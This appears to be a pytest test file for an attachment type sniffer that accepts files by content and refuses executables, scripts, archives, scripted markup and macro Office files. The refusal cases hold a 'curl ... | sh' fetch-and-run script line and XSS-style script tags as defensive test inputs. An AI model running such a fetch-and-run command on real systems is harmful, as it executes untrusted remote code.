"""ADR 0023 A3: allowed by content, not by name."""

import attachment_samples as samples
import pytest

from vibesoar_attachments import (
    MAX_FILE_BYTES,
    AttachmentKind,
    AttachmentRefusedError,
    RefusalCode,
    RefusalReason,
    sniff,
)
from vibesoar_attachments.sniff import DOCX, PPTX, XLSX

IMAGE = AttachmentKind.IMAGE
DOCUMENT = AttachmentKind.DOCUMENT
CSV_DECLARED_AS_EXCEL_BY_WINDOWS = (
    b"a,b\n1,2\n",
    "x.csv",
    "application/vnd.ms-excel",
    DOCUMENT,
    "text/csv",
)
"""Windows declares CSV as Excel; it is still a CSV by content and name."""


@pytest.mark.parametrize(
    ("data", "name", "declared", "kind", "media_type"),
    [
        (
            samples.image_bytes("PNG"),
            "screenshot-2026-11-06-1432.png",
            "image/png",
            IMAGE,
            "image/png",
        ),
        (samples.image_bytes("JPEG"), "photo.JPG", "image/jpeg", IMAGE, "image/jpeg"),
        (samples.image_bytes("JPEG"), "photo.jpeg", None, IMAGE, "image/jpeg"),
        (samples.animated_gif(), "spinner.gif", "image/gif", IMAGE, "image/gif"),
        (samples.image_bytes("WEBP"), "console.webp", "image/webp", IMAGE, "image/webp"),
        (samples.pdf(), "report.pdf", "application/pdf", DOCUMENT, "application/pdf"),
        (samples.docx(), "memo.docx", DOCX, DOCUMENT, DOCX),
        (samples.xlsx(), "hosts.xlsx", "application/octet-stream", DOCUMENT, XLSX),
        (samples.pptx(), "briefing.pptx", PPTX, DOCUMENT, PPTX),
        (b"plain notes\n", "notes.txt", "text/plain", DOCUMENT, "text/plain"),
        (b"2026-11-06T14:32Z deny 203.0.113.47\n", "proxy.log", "", DOCUMENT, "text/plain"),
        (b"host,ip\nLAPTOP-ZH-0412,192.0.2.15\n", "hosts.csv", "text/csv", DOCUMENT, "text/csv"),
        CSV_DECLARED_AS_EXCEL_BY_WINDOWS,
        (b'{"ip": "198.51.100.7"}', "ioc.json", "application/json", DOCUMENT, "application/json"),
        (
            b"From: alerts@bank.example\r\nSubject: Test\r\n\r\nBody\r\n",
            "phish.eml",
            "message/rfc822",
            DOCUMENT,
            "text/plain",
        ),
        (
            "Grüezi, Zürich\n".encode(),
            "utf8.txt",
            "text/plain; charset=utf-8",
            DOCUMENT,
            "text/plain",
        ),
        (b"\xef\xbb\xbfwith BOM\n", "bom.txt", None, DOCUMENT, "text/plain"),
    ],
)
def test_allowed_types(
    data: bytes, name: str, declared: str | None, kind: AttachmentKind, media_type: str
) -> None:
    sniffed = sniff(data, name, declared)
    assert sniffed.kind is kind
    assert sniffed.media_type == media_type


def _refused(data: bytes, name: str, declared: str | None = None) -> AttachmentRefusedError:
    with pytest.raises(AttachmentRefusedError) as caught:
        sniff(data, name, declared)
    return caught.value


@pytest.mark.parametrize(
    ("data", "name", "declared", "reason"),
    [
        (
            samples.pe_executable(),
            "setup.exe",
            "application/x-msdownload",
            RefusalReason.EXECUTABLE,
        ),
        (samples.pe_executable(), "invoice.pdf", "application/pdf", RefusalReason.EXECUTABLE),
        (samples.elf_executable(), "agent", None, RefusalReason.EXECUTABLE),
        (samples.elf_executable(), "agent.txt", "text/plain", RefusalReason.EXECUTABLE),
        (b"#!/bin/sh\ncurl http://203.0.113.47/x | sh\n", "fix.sh", None, RefusalReason.SCRIPT),
        (b"#!/bin/sh\necho renamed\n", "fix.txt", "text/plain", RefusalReason.SCRIPT),
        (
            samples.zip_bytes({"a.txt": b"hello"}),
            "logs.zip",
            "application/zip",
            RefusalReason.ARCHIVE,
        ),
        (samples.zip_bytes({"a.txt": b"hello"}), "logs.docx", DOCX, RefusalReason.ARCHIVE),
        (samples.seven_zip(), "logs.7z", "application/x-7z-compressed", RefusalReason.ARCHIVE),
        (b"\x1f\x8b\x08\x00" + bytes(16), "logs.gz", None, RefusalReason.ARCHIVE),
        (
            b'<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>',
            "logo.svg",
            "image/svg+xml",
            RefusalReason.MARKUP,
        ),
        (
            b"<!DOCTYPE html><html><body>hi</body></html>",
            "page.html",
            "text/html",
            RefusalReason.MARKUP,
        ),
        (b"<html><script>alert(1)</script></html>", "page.txt", "text/plain", RefusalReason.MARKUP),
        (b'<?xml version="1.0"?><root/>', "data.xml", "application/xml", RefusalReason.MARKUP),
        (b"  \n<?xml version='1.0'?><a/>", "data.txt", "text/plain", RefusalReason.MARKUP),
        (b"{\\rtf1\\ansi hello}", "letter.txt", "text/plain", RefusalReason.RICH_TEXT),
        (samples.docm(), "budget.docm", None, RefusalReason.MACRO_OFFICE),
        (samples.docm(), "budget.docx", DOCX, RefusalReason.MACRO_OFFICE),
        (samples.docx_with_vba(), "memo.docx", DOCX, RefusalReason.MACRO_OFFICE),
        (
            samples.ooxml(
                samples.XLSX_MAIN, "xl/workbook.xml", {"xl/macrosheets/sheet1.xml": b"<x/>"}
            ),
            "book.xlsx",
            XLSX,
            RefusalReason.MACRO_OFFICE,
        ),
        (
            samples.ooxml(
                samples.DOCX_MAIN, "word/document.xml", {"word/activeX/activeX1.bin": b"x"}
            ),
            "form.docx",
            DOCX,
            RefusalReason.MACRO_OFFICE,
        ),
        (samples.legacy_doc(), "old.doc", "application/msword", RefusalReason.LEGACY_OFFICE),
        (samples.legacy_doc(), "old.docx", DOCX, RefusalReason.LEGACY_OFFICE),
        (samples.image_bytes("PNG"), "report.pdf", "application/pdf", RefusalReason.NAME_MISMATCH),
        (samples.image_bytes("PNG"), "report.pdf", None, RefusalReason.NAME_MISMATCH),
        (
            samples.image_bytes("PNG"),
            "screenshot.png",
            "image/jpeg",
            RefusalReason.DECLARED_TYPE_MISMATCH,
        ),
        (samples.image_bytes("PNG"), "noextension", "image/png", RefusalReason.NAME_MISMATCH),
        (samples.image_bytes("PNG"), ".png", "image/png", RefusalReason.NAME_MISMATCH),
        (samples.image_bytes("PNG"), "shot.png.exe", "image/png", RefusalReason.NAME_MISMATCH),
        (samples.pdf(), "report.txt", "text/plain", RefusalReason.NAME_MISMATCH),
        (
            samples.pdf() + samples.image_bytes("JPEG"),
            "report.pdf",
            "application/pdf",
            RefusalReason.PDF_TRAILING_DATA,
        ),
        (
            samples.image_bytes("JPEG")[:3] + samples.pdf(),
            "report.pdf",
            "application/pdf",
            RefusalReason.NAME_MISMATCH,
        ),
        (
            samples.pdf() + samples.zip_bytes({"a": b"b"}),
            "report.pdf",
            None,
            RefusalReason.PDF_TRAILING_DATA,
        ),
        (b"%PDF-1.7\n1 0 obj\n", "cut.pdf", "application/pdf", RefusalReason.PDF_MALFORMED),
        (b"notes\x00with a NUL\n", "notes.txt", "text/plain", RefusalReason.TEXT_NUL_BYTES),
        ("UTF-16 text".encode("utf-16"), "notes.txt", "text/plain", RefusalReason.TEXT_NUL_BYTES),
        (b"latin-1 \xe9t\xe9\n", "notes.txt", "text/plain", RefusalReason.TEXT_NOT_UTF8),
        (b"plain text", "notes.md", "text/markdown", RefusalReason.NAME_MISMATCH),
        (b"plain text", "notes.json", "application/pdf", RefusalReason.DECLARED_TYPE_MISMATCH),
        (b"", "empty.txt", "text/plain", RefusalReason.EMPTY),
        (b"BM" + bytes(64), "image.bmp", "image/bmp", RefusalReason.TEXT_NUL_BYTES),
    ],
)
def test_refused_classes(
    data: bytes, name: str, declared: str | None, reason: RefusalReason
) -> None:
    refused = _refused(data, name, declared)
    assert refused.reason is reason
    assert refused.code is RefusalCode.TYPE_REFUSED


def test_too_large() -> None:
    refused = _refused(b"a" * (MAX_FILE_BYTES + 1), "big.txt", "text/plain")
    assert refused.code is RefusalCode.TOO_LARGE
    assert refused.reason is RefusalReason.FILE_TOO_LARGE
    assert sniff(b"a" * MAX_FILE_BYTES, "edge.txt", "text/plain").media_type == "text/plain"


def test_ooxml_with_a_comment_or_trailing_bytes_is_refused() -> None:
    commented = samples.zip_bytes(
        {"[Content_Types].xml": samples.content_types(samples.DOCX_MAIN)}, comment=b"hidden"
    )
    assert _refused(commented, "memo.docx", DOCX).reason is RefusalReason.ARCHIVE
    assert (
        _refused(samples.docx() + b"MZ payload", "memo.docx", DOCX).reason is RefusalReason.ARCHIVE
    )


def test_ooxml_entry_limits() -> None:
    many = {f"word/media/p{index}.xml": b"" for index in range(5001)}
    crowded = samples.ooxml(samples.DOCX_MAIN, "word/document.xml", many)
    assert _refused(crowded, "memo.docx", DOCX).reason is RefusalReason.ARCHIVE
    long_name = samples.ooxml(samples.DOCX_MAIN, "word/document.xml", {"w/" + "a" * 600: b""})
    assert _refused(long_name, "memo.docx", DOCX).reason is RefusalReason.OFFICE_MALFORMED


def test_ooxml_template_or_two_main_parts_is_refused() -> None:
    template = samples.ooxml(
        "application/vnd.openxmlformats-officedocument.wordprocessingml.template.main+xml",
        "word/document.xml",
    )
    assert _refused(template, "memo.docx", DOCX).reason is RefusalReason.ARCHIVE
    both = samples.zip_bytes(
        {
            "[Content_Types].xml": samples.content_types(samples.DOCX_MAIN)
            + samples.content_types(samples.XLSX_MAIN)
        }
    )
    assert _refused(both, "memo.docx", DOCX).reason is RefusalReason.ARCHIVE


def test_refusal_message_is_safe_to_log() -> None:
    refused = _refused(samples.pe_executable(), "Q3-salaries-rkeller.exe", None)
    assert str(refused) == "attachment_type_refused: executable"
    assert "rkeller" not in repr(refused.args)
